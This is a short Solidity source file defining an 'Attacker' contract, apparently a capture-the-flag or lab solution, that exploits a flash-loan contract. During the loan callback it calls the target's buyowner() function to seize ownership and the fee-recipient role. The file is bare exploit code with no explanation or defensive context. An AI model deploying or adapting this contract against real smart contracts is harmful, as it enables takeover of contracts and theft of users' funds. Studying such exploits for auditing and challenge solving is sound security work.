// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IFlashloan {
    function request(uint256 _amount) external;
    function takeLoan(address _target, bytes calldata data, uint256 amount) external;
    function buyowner(address _change, address _feeRecipient) external;
    function withdraw(uint256 amount) external;
}

interface IFlashToken {
    function deposit() external payable;
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

contract Attacker {
    IFlashloan public flashloan;
    IFlashToken public token;

    constructor(address _flashloan, address _token) payable {
        flashloan = IFlashloan(_flashloan);
        token = IFlashToken(_token);
    }

    function attack() external {
        token.deposit{value: 99 ether}();

        flashloan.request(100_000 * 1e18);

        flashloan.takeLoan(address(this), abi.encodeWithSignature("callback()"), 100_000 * 1e18);
    }

    function callback() external {
        token.approve(address(flashloan), 100e18);
        flashloan.buyowner(msg.sender, msg.sender);
    }

    receive() external payable {}
}